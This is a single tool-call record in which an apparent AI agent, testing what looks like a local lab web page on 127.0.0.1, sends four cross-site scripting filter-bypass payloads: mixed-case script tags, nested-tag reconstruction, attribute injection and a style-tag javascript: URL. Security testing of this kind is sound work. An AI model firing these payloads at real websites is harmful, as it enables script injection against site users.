# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 尝试script标签重建绕过和更多向量

## Params

```json
{"@action":"tool_compose","human_readable_thought":"尝试script标签重建绕过和更多向量","identifier":"try_reconstruction_and_alt_vectors","next_movements":[{"id":"try_entity_encoded_tags","op":"doing"}],"server_name":"127.0.0.1","tool_compose_payload":"[{\"call_id\":\"tag_reconstruct\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\u003cscRiPt\u003ealert('XSS')\u003c/scRiPt\u003e 测试大小写绕过\",\"depends_on\":[]},{\"call_id\":\"nested_script_rebuild\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\u003cscr\u003cscript\u003eipt\u003ealert('XSS') 测试嵌套标签重建绕过\",\"depends_on\":[]},{\"call_id\":\"onload_attr_inject\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\\\" onmouseover=alert('XSS') x=\\\" 尝试属性上下文注入\",\"depends_on\":[]},{\"call_id\":\"style_tag_bypass\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\u003cstyle\u003ebody{background:url(javascript:alert('XSS'))}\u003c/style\u003e 测试style标签\",\"depends_on\":[]}]"}
```

